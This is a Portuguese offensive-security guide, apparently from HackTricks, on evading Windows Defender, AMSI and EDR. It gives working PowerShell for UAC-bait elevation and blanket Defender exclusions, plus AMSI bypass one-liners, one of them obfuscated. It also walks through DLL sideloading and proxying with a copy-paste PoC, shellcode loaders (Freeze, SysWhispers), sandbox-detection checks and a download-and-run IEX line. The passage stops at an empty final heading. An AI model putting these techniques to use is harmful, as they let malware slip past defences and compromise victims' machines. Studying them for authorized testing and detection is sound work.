# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Evasão de antivírus (AV)

{{#include ../banners/hacktricks-training.md}}

**Esta página foi escrita inicialmente por** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Parar o Defender

- [defendnot](https://github.com/es3n1n/defendnot): uma ferramenta para impedir o funcionamento do Windows Defender.
- [no-defender](https://github.com/es3n1n/no-defender): uma ferramenta para impedir o funcionamento do Windows Defender, fingindo ser outro antivírus.
- [Desativar o Defender se você for administrador](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Isca de UAC no estilo de instalador antes de adulterar o Defender

Carregadores públicos disfarçados de trapaças de jogos frequentemente são distribuídos como instaladores não assinados de Node.js/Nexe que primeiro **solicitam elevação ao usuário** e só então neutralizam o Defender. O fluxo é simples:

1. Verifica se há contexto administrativo com `net session`. O comando só é bem-sucedido quando quem o executa tem direitos de administrador; portanto, uma falha indica que o carregador está sendo executado como usuário padrão.
2. Reinicia-se imediatamente com o verbo `RunAs` para acionar a esperada solicitação de consentimento do UAC, preservando a linha de comando original.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

As vítimas já acreditam que estão instalando software “crackeado”, então geralmente aceitam a solicitação, concedendo ao malware os direitos necessários para alterar a política do Defender.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Exclusões abrangentes de `MpPreference` para cada letra de unidade

Depois de obter elevação, cadeias no estilo GachiLoader maximizam os pontos cegos do Defender em vez de desativar o serviço por completo. Primeiro, o carregador encerra o monitor da interface gráfica (`taskkill /F /IM SecHealthUI.exe`) e, em seguida, adiciona **exclusões extremamente abrangentes** para que todos os perfis de usuário, diretórios do sistema e discos removíveis fiquem fora do alcance da verificação:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Principais observações:

- O loop percorre todos os sistemas de arquivos montados (D:\, E:\, pen drives USB etc.) para que **qualquer carga futura gravada em qualquer lugar do disco seja ignorada**.
- A exclusão da extensão `.sys` é preventiva: os invasores reservam a opção de carregar drivers não assinados posteriormente sem voltar a mexer no Defender.
- Todas as alterações são gravadas em `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, permitindo que estágios posteriores confirmem que as exclusões persistem ou as ampliem sem acionar o UAC novamente.

Como nenhum serviço do Defender é interrompido, verificações superficiais de integridade continuam informando que o “antivírus está ativo”, embora a inspeção em tempo real nunca verifique esses caminhos.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Metodologia de evasão de antivírus**

Atualmente, os antivírus usam métodos diferentes para verificar se um arquivo é malicioso: detecção estática, análise dinâmica e, no caso dos EDRs mais avançados, análise comportamental.

### <span class="translation-source-anchor" id="static-detection"></span>**Detecção estática**

A detecção estática é feita identificando cadeias de caracteres maliciosas conhecidas ou sequências de bytes em um binário ou script, além de extrair informações do próprio arquivo (por exemplo, descrição do arquivo, nome da empresa, assinaturas digitais, ícone, soma de verificação etc.). Isso significa que o uso de ferramentas públicas conhecidas pode fazer com que você seja detectado mais facilmente, pois elas provavelmente já foram analisadas e identificadas como maliciosas. Há algumas maneiras de contornar esse tipo de detecção:

- **Criptografia**

Se você criptografar o binário, o AV não conseguirá detectar seu programa, mas será necessário algum tipo de carregador para descriptografá-lo e executar o programa na memória.

- **Ofuscação**

Às vezes, basta alterar algumas strings no binário ou script para que ele passe pelo AV, mas isso pode ser uma tarefa demorada, dependendo do que você está tentando ofuscar.

- **Ferramentas personalizadas**

Se você desenvolver suas próprias ferramentas, não haverá assinaturas maliciosas conhecidas, mas isso exige muito tempo e esforço.

> [!TIP]
> Uma boa maneira de verificar a detecção estática do Windows Defender é usar o [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Basicamente, ele divide o arquivo em vários segmentos e solicita ao Defender que verifique cada um individualmente. Assim, ele pode indicar exatamente quais strings ou bytes do seu binário foram sinalizados.

Recomendo muito que você confira esta [playlist do YouTube](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) sobre técnicas práticas para escapar da detecção por AV.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Testes offline de recursos de PE para classificadores estáticos

Os bytes de uma carga útil compactada ou criptografada são apenas uma das entradas de um classificador estático. O EMBER2024 extrai recursos de PE, incluindo importações, exportações, seções, cabeçalhos e dados do Authenticode.<sup>[[48]](#references)</sup> Em um experimento com um carregador, adicionar 141 importações com aparência benigna reduziu em 93% a pontuação de maliciosidade do EMBER2024, enquanto importações associadas a malware a elevaram. Esse é um resultado para aquele modelo e aquelas amostras, não um método confiável para contornar um produto AV/EDR específico.<sup>[[50]](#references)</sup>

Em um teste autorizado de carregador, mantenha a carga útil e o caminho de execução constantes, altere uma variável de compilação planejada por variante e compare as pontuações offline. Inspecione os recursos de PE resultantes, pois uma alteração na compilação pode afetar mais de um grupo de recursos.<sup>[[49]](#references)[[50]](#references)</sup> Para manter as importações planejadas na IAT, chame as APIs Win32 escolhidas a partir de código alcançável. Varie a seleção e distribua os pontos de chamada entre as compilações, em vez de criar uma função fixa de camuflagem que possa se tornar uma assinatura. O experimento também relatou pontuações mais baixas com assinatura de código válida, entradas de exportação e mais funções que aumentam `.pdata`; assinaturas inválidas tiveram pouco efeito, e o efeito de `.pdata` foi pequeno.<sup>[[50]](#references)</sup>

O pacote `thrember` fornece extração de recursos e modelos de benchmark. Depois de instalá-lo, use `thrember.download_models("models")` com um diretório `models` existente e, em seguida, execute o avaliador a partir do diretório pai: a função auxiliar de download altera o diretório de trabalho atual. O classificador de PE pode avaliar uma pasta de compilações sem enviá-las a um serviço de verificação:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Mantenha fixas as versões do modelo e do extrator de recursos durante a comparação. Uma pontuação offline mais baixa apenas mostra como esse classificador reage ao binário alterado; ela não comprova que houve evasão da análise comportamental, da emulação, ou de um modelo diferente de um fornecedor.<sup>[[49]](#references)[[50]](#references)</sup> Para conhecer a [polimorfia por compilação e a camuflagem do binário externo em cargas úteis virtualizadas](virtualized-payload-execution.md#camouflaging-the-outer-go-executable), consulte o modelo de execução separado.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Análise dinâmica**

A análise dinâmica ocorre quando o antivírus executa seu binário em uma sandbox e observa atividades maliciosas (por exemplo, tentar descriptografar e ler as senhas do navegador, fazer um minidump do LSASS etc.). Esta parte pode ser um pouco mais complicada, mas veja algumas coisas que você pode fazer para escapar das sandboxes.

- **Aguardar antes da execução** Dependendo de como é implementado, pode ser uma ótima maneira de contornar a análise dinâmica do antivírus. Os antivírus têm pouquíssimo tempo para analisar arquivos sem interromper o fluxo de trabalho do usuário; por isso, longos períodos de espera podem atrapalhar a análise de binários. O problema é que muitas sandboxes de antivírus podem simplesmente pular a espera, dependendo de como isso é implementado.
- **Verificar os recursos da máquina** Geralmente, as sandboxes têm pouquíssimos recursos disponíveis (por exemplo, < 2 GB de RAM); caso contrário, poderiam deixar a máquina do usuário mais lenta. Você também pode ser bastante criativo aqui, por exemplo, verificando a temperatura da CPU ou até a velocidade das ventoinhas; nem tudo estará implementado na sandbox.
- **Verificações específicas da máquina** Se você quiser atingir um usuário cuja estação de trabalho esteja associada ao domínio "contoso.local", pode verificar o domínio do computador para ver se corresponde ao que você especificou. Se não corresponder, pode fazer seu programa sair.

Acontece que o nome do computador da sandbox do Microsoft Defender é HAL9TH. Portanto, você pode verificar o nome do computador no seu malware antes da detonação. Se o nome corresponder a HAL9TH, isso significa que você está dentro da sandbox do Defender; nesse caso, pode fazer seu programa sair.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>fonte: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Algumas outras dicas muito boas de [@mgeeky](https://twitter.com/mariuszbit) para se opor às sandboxes

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Discord Red Team VX</a> canal #malware-dev</p></figcaption></figure>

Como dissemos anteriormente nesta publicação, **ferramentas públicas** acabarão **sendo detectadas**; portanto, você deve se perguntar:

Por exemplo, se você quiser extrair o LSASS, **precisa mesmo usar o mimikatz**? Ou poderia usar outro projeto menos conhecido que também extrai o LSASS?

A resposta certa provavelmente é a segunda opção. Tomando o mimikatz como exemplo, ele provavelmente é uma das ferramentas — se não a ferramenta — mais sinalizadas pelos antivírus e EDRs. Embora o projeto em si seja muito interessante, também é um pesadelo contornar os antivírus usando-o; então, procure alternativas para alcançar o que deseja.

> [!TIP]
> Ao modificar seus payloads para escapar da detecção, lembre-se de **desativar o envio automático de amostras** no Defender e, por favor, falando sério, **NÃO ENVIE PARA O VIRUSTOTAL** se seu objetivo é escapar da detecção a longo prazo. Se quiser verificar se um antivírus específico detecta seu payload, instale-o em uma VM, tente desativar o envio automático de amostras e teste-o lá até ficar satisfeito com o resultado.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>Executáveis versus DLLs

Sempre que possível, **priorize o uso de DLLs para escapar da detecção**. Na minha experiência, os arquivos DLL costumam ser **bem menos detectados** e analisados; por isso, é um truque muito simples para evitar a detecção em alguns casos (desde que seu payload possa ser executado como uma DLL, é claro).

Como podemos ver nesta imagem, um payload DLL do Havoc tem uma taxa de detecção de 4/26 no antiscan.me, enquanto o payload EXE tem uma taxa de detecção de 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>comparação no antiscan.me entre um payload EXE normal do Havoc e um DLL normal do Havoc</p></figcaption></figure>

Agora mostraremos alguns truques que você pode usar com arquivos DLL para ser muito mais furtivo.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>Carregamento lateral e proxy de DLL

**O carregamento lateral de DLL** aproveita a ordem de pesquisa de DLLs usada pelo carregador, posicionando o aplicativo vítima e os payloads maliciosos lado a lado.

Você pode verificar quais programas são suscetíveis ao carregamento lateral de DLL usando o [Siofra](https://github.com/Cybereason/siofra) e o seguinte script do PowerShell:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Este comando exibirá a lista de programas suscetíveis a sequestro de DLL dentro de "C:\Program Files\\" e os arquivos DLL que eles tentam carregar.

Recomendo muito que você **explore por conta própria programas suscetíveis a DLL Hijacking/Sideloading**; essa técnica é bastante furtiva quando executada corretamente, mas você pode ser pego facilmente se usar programas de DLL Sideloading conhecidos publicamente.

Apenas colocar uma DLL maliciosa com o nome que um programa espera carregar não fará com que seu payload seja carregado, pois o programa espera encontrar algumas funções específicas dentro dessa DLL. Para corrigir esse problema, usaremos outra técnica chamada **DLL Proxying/Forwarding**.

O **DLL Proxying** encaminha as chamadas feitas pelo programa da DLL proxy (e maliciosa) para a DLL original, preservando assim a funcionalidade do programa e permitindo executar seu payload.

Usarei o projeto [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) de [@flangvik](https://twitter.com/Flangvik/)

Estas são as etapas que segui:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

O último comando nos fornecerá 2 arquivos: um modelo de código-fonte de DLL e a DLL original renomeada.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Estes são os resultados:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Tanto nosso shellcode (codificado com [SGN](https://github.com/EgeBalci/sgn)) quanto a DLL proxy têm uma taxa de detecção de 0/26 em [antiscan.me](https://antiscan.me)! Eu diria que isso é um sucesso.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Recomendo **muito** que você assista ao [VOD da transmissão de S3cur3Th1sSh1t no Twitch](https://www.twitch.tv/videos/1644171543) sobre DLL Sideloading e também ao [vídeo do ippsec](https://www.youtube.com/watch?v=3eROsG_WNpE) para aprender mais sobre o que discutimos em maior profundidade.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Abuso de exports encaminhados (ForwardSideLoading)

Módulos PE do Windows podem exportar funções que são, na verdade, "forwarders": em vez de apontar para código, a entrada de exportação contém uma string ASCII no formato `TargetDll.TargetFunc`. Quando um chamador resolve a exportação, o carregador do Windows:

- Carrega `TargetDll` se ainda não estiver carregada
- Resolve `TargetFunc` a partir dela

Comportamentos importantes a entender:
- Se `TargetDll` for uma KnownDLL, ela será fornecida pelo namespace protegido KnownDLLs (por exemplo, ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Se `TargetDll` não for uma KnownDLL, a ordem normal de busca de DLL será usada, incluindo o diretório do módulo que está realizando a resolução do encaminhamento.

Isso possibilita uma primitiva indireta de sideloading: encontre uma DLL assinada que exporte uma função encaminhada para um nome de módulo que não seja uma KnownDLL e, em seguida, coloque essa DLL assinada junto a uma DLL controlada pelo atacante, cujo nome seja exatamente igual ao do módulo de destino encaminhado. Quando a exportação encaminhada é invocada, o carregador resolve o encaminhamento e carrega sua DLL do mesmo diretório, executando seu DllMain.<sup>[[13]](#references)</sup>

Exemplo observado no Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` não é uma KnownDLL, então é resolvida pela ordem normal de busca.

PoC (copiar e colar):
1) Copie a DLL de sistema assinada para uma pasta com permissão de gravação
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Coloque uma `NCRYPTPROV.dll` maliciosa na mesma pasta. Um DllMain mínimo basta para obter execução de código; você não precisa implementar a função encaminhada para acionar o DllMain.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Acione o encaminhamento com um LOLBin assinado:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Comportamento observado:
- rundll32 (assinado) carrega a `keyiso.dll` lado a lado (assinada)
- Ao resolver `KeyIsoSetAuditingInterface`, o carregador segue o encaminhamento para `NCRYPTPROV.SetAuditingInterface`
- Em seguida, o carregador carrega `NCRYPTPROV.dll` de `C:\test` e executa seu `DllMain`
- Se `SetAuditingInterface` não estiver implementada, você receberá um erro de "API ausente" somente depois que `DllMain` já tiver sido executado

Dicas para investigar:
- Concentre-se em exportações encaminhadas cujo módulo de destino não seja uma KnownDLL. As KnownDLLs estão listadas em `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Você pode enumerar exportações encaminhadas com ferramentas como:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Consulte o inventário de encaminhadores do Windows 11 para procurar candidatos: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Ideias de detecção/defesa:
- Monitore LOLBins (por exemplo, rundll32.exe) carregando DLLs assinadas de caminhos fora do sistema, seguidas pelo carregamento de DLLs que não são KnownDLLs com o mesmo nome-base, a partir desse diretório
- Gere alertas para cadeias de processos/módulos como: `rundll32.exe` → `keyiso.dll` fora do sistema → `NCRYPTPROV.dll` em caminhos graváveis pelo usuário
- Aplique políticas de integridade de código (WDAC/AppLocker) e negue permissões de gravação e execução nos diretórios de aplicativos

## <span class="translation-source-anchor" id="freeze"></span>[**Congele**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Você pode usar o Freeze para carregar e executar seu shellcode de maneira furtiva.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> A evasão é um eterno jogo de gato e rato: o que funciona hoje pode ser detectado amanhã. Portanto, nunca dependa de apenas uma ferramenta; se possível, tente combinar várias técnicas de evasão.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Syscalls diretas/indiretas e resolução de SSN (SysWhispers4)

Os EDRs geralmente instalam **hooks inline em modo de usuário** nos stubs de syscall de `ntdll.dll`. Para contornar esses hooks, você pode gerar stubs de syscall **diretos** ou **indiretos** que carregam o **SSN** correto (número do serviço do sistema) e fazem a transição para o modo kernel sem executar o ponto de entrada da exportação com hook.<sup>[[32]](#references)</sup>

**Opções de invocação:**
- **Direta (incorporada)**: emite uma instrução `syscall`/`sysenter`/`SVC #0` no stub gerado (sem atingir uma exportação de `ntdll`).
- **Indireta**: salta para um gadget `syscall` existente dentro de `ntdll` para que a transição para o kernel pareça ter origem em `ntdll` (útil para evasão heurística); a opção **indireta aleatória** escolhe um gadget de um conjunto a cada chamada.
- **Caça ao egg**: evite incorporar em disco a sequência de opcode estática `0F 05`; resolva uma sequência de syscall em tempo de execução.

**Estratégias de resolução de SSNs resistentes a hooks:**
- **FreshyCalls (ordenação por VA)**: infere SSNs ordenando os stubs de chamadas de sistema por endereço virtual, em vez de ler os bytes dos stubs.
- **SyscallsFromDisk**: mapeia um `\KnownDlls\ntdll.dll` limpo, lê os SSNs de seu `.text` e, em seguida, desfaz o mapeamento (contorna todos os hooks em memória).
- **RecycledGate**: combina a inferência de SSNs por ordenação de VA com a validação de opcodes quando o stub está limpo; se estiver com hook, recorre à inferência por VA.
- **HW Breakpoint**: define DR0 na instrução `syscall` e usa um VEH para capturar o SSN de `EAX` em tempo de execução, sem analisar bytes com hooks.

Exemplo de uso do SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Ao analisar exports de chamadas de sistema de um `ntdll` x64 limpo para obter um SSN, aceite tanto `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) quanto a mesma sequência precedida por `F3 0F 1E FA` (`endbr64`). A última é um stub prefixado com CET: um analisador que presume que o SSN está sempre em um único deslocamento fixo não o detectará. Se a inicialização de chamadas de sistema indiretas falhar e o carregador recorrer a `GetProcAddress`, as chamadas por meio desses exports poderão voltar a encontrar hooks em modo de usuário.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Exports alternativos de chamadas de sistema em `tprtdll.dll`

O projeto informa que `tprtdll.dll` é uma DLL assinada pela Microsoft, presente em `C:\Windows\System32\` no Windows 11 build 26100 e posteriores. Ela tem endereços de código separados dos de `ntdll.dll`; portanto, um hook que altera apenas um ponto de entrada de chamada de sistema de `ntdll` não altera o stub correspondente de `tprtdll`. Ao contrário dos métodos de resolução de SSN acima, essa abordagem carrega `tprtdll.dll` e chama diretamente um export `Nt*` ou `Zw*` disponível por meio de `GetProcAddress`. Verifique se a DLL e os exports necessários existem e use os protótipos apropriados das funções NT.<sup>[[55]](#references)</sup>

A PoC de auto-injeção usa `tprtdll!NtAllocateVirtualMemoryEx` para alocar memória RW, copia bytes com `memcpy` e altera a região para RX com `tprtdll!ZwProtectVirtualMemory`, e inicia uma thread com `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> A variante entre processos precisa de um identificador acessível do processo de destino e usa `WriteProcessMemory` para copiar os dados.<sup>[[57]](#references)</sup> O inventário de exports do projeto não inclui `NtOpenProcess`, `NtWriteVirtualMemory` nem `NtCreateThreadEx`; portanto, nem todas as operações de injeção podem usar um export alternativo.<sup>[[55]](#references)</sup>

A PoC não demonstra que `RtlCreateUserThread` seja um stub de chamada de sistema direto nem que suas chamadas internas evitem hooks de `ntdll` apenas porque o export foi resolvido de `tprtdll`.<sup>[[56]](#references)</sup> O exemplo entre processos também incorpora os endereços de `WinExec` e `ExitThread` resolvidos no injetor; esses endereços precisam ser válidos no processo de destino para que a carga útil do exemplo funcione.<sup>[[57]](#references)</sup>

Isso contorna apenas hooks restritos aos exports correspondentes de `ntdll`; não oculta as chamadas de sistema do monitoramento em nível de kernel.<sup>[[55]](#references)</sup> Para uma técnica de injeção que, em vez disso, evita gravações remotas e a criação de novas threads, consulte [Sequestro de threads por chamadas de nome e de threads em espera](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (Interface de Verificação Antimalware)

A AMSI foi criada para impedir o [malware sem arquivo](https://en.wikipedia.org/wiki/Fileless_malware). Inicialmente, os antivírus só eram capazes de verificar **arquivos no disco**; assim, se fosse possível executar cargas úteis **diretamente na memória**, o antivírus não teria como impedir isso, pois não teria visibilidade suficiente.

O recurso AMSI está integrado a estes componentes do Windows.

- Controle de Conta de Usuário, ou UAC (elevação de EXE, COM, MSI ou instalação de ActiveX)
- PowerShell (scripts, uso interativo e avaliação dinâmica de código)
- Windows Script Host (wscript.exe e cscript.exe)
- JavaScript e VBScript
- macros VBA do Office

Isso permite que soluções antivírus inspecionem o comportamento dos scripts expondo o conteúdo deles em um formato não criptografado nem ofuscado.

A execução de `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` produzirá o seguinte alerta no Windows Defender.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Observe como ele acrescenta `amsi:` e, em seguida, o caminho para o executável a partir do qual o script foi executado; neste caso, powershell.exe

Não gravamos nenhum arquivo no disco, mas ainda assim fomos detectados na memória por causa do AMSI.

Além disso, a partir do **.NET 4.8**, o código C# também é executado pelo AMSI. Isso afeta até mesmo `Assembly.Load(byte[])` para carregar a execução na memória. Por isso, recomenda-se usar versões mais antigas do .NET (como a 4.7.2 ou anteriores) para execução na memória, caso queira evitar o AMSI.

Há algumas maneiras de contornar o AMSI:

- **Ofuscação**

Como o AMSI trabalha principalmente com detecções estáticas, modificar os scripts que você tenta carregar pode ser uma boa maneira de evitar a detecção.

No entanto, o AMSI é capaz de desofuscar scripts mesmo que tenham várias camadas, então a ofuscação pode ser uma má opção, dependendo de como for feita. Isso torna a evasão pouco direta. Ainda assim, às vezes basta alterar alguns nomes de variáveis para ficar tudo bem; portanto, depende do quanto algo foi sinalizado.

- **Desvio do AMSI**

Como o AMSI é implementado carregando uma DLL no processo do powershell (e também do cscript.exe, wscript.exe etc.), é possível adulterá-lo facilmente, mesmo executando como usuário sem privilégios. Devido a essa falha na implementação do AMSI, pesquisadores encontraram várias maneiras de escapar da verificação do AMSI.

**Forçar um erro**

Forçar a falha da inicialização do AMSI (amsiInitFailed) fará com que nenhuma verificação seja iniciada para o processo atual. Isso foi divulgado originalmente por [Matt Graeber](https://twitter.com/mattifestation), e a Microsoft desenvolveu uma assinatura para impedir seu uso generalizado.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Bastou uma linha de código PowerShell para tornar o AMSI inutilizável no processo atual do PowerShell. Essa linha, é claro, foi sinalizada pelo próprio AMSI; portanto, é preciso modificá-la para usar essa técnica.

Aqui está um desvio do AMSI modificado que retirei deste [Gist do GitHub](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db).

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Tenha em mente que isso provavelmente será sinalizado assim que esta publicação for lançada; portanto, você não deve publicar nenhum código se seu plano for permanecer indetectável.

**Modificação de memória**

Essa técnica foi descoberta inicialmente por [@RastaMouse](https://twitter.com/_RastaMouse/) e envolve encontrar o endereço da função "AmsiScanBuffer" em amsi.dll (responsável por verificar as entradas fornecidas pelo usuário) e sobrescrevê-la com instruções para retornar o código E_INVALIDARG. Dessa forma, o resultado da verificação propriamente dita será 0, que é interpretado como um resultado limpo.

> [!TIP]
> Leia [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) para obter uma explicação mais detalhada.

Há também muitas outras técnicas usadas para contornar o AMSI com o PowerShell. Confira [**esta página**](basic-powershell-for-pentesters/index.html#amsi-bypass) e [**este repositório**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) para saber mais.

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>Contrabando de ScriptBlock do PowerShell por meio de nós AST incompatíveis

Um `ScriptBlockAst` do PowerShell pode combinar a **extensão de origem** de um bloco analisado com o **`EndBlock` executável** de outro.<sup>[[58]](#references)[[59]](#references)</sup> O AMSI e o registro de blocos de script podem receber a extensão benigna enquanto o PowerShell compila as instruções substituídas.<sup>[[58]](#references)</sup> Ao contrário dos patches de `amsi.dll` acima, isso não modifica o AMSI.<sup>[[58]](#references)</sup> A incompatibilidade se aplica ao bloco de script criado, não a scripts subsequentes no processo.<sup>[[58]](#references)</sup>

O exemplo inofensivo a seguir cria essa incompatibilidade e invoca o resultado. A extensão diz `Hello`; o bloco final copiado executa `World` no lugar.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Os trechos publicados de PowerShell constroem `$sb`, mas **não** o invocam; `& $sb` é necessário para mostrar a incompatibilidade neste exemplo independente. A inicialização não utilizada de `System.Net.WebClient` não faz parte do mecanismo AST.<sup>[[59]](#references)[[60]](#references)</sup> O registro de blocos de script pode gravar texto enganoso, mas o registro de módulos ainda pode revelar os comandos executados.<sup>[[58]](#references)[[60]](#references)</sup> Isso não é um desvio completo do registro. O [exemplo separado de resolução de módulos e cmdlets do PowerShell](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) tem pré-requisitos diferentes.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Redirecionamento do ponteiro de varredura do AMSI COM em vez de aplicar patch em `AmsiScanBuffer`

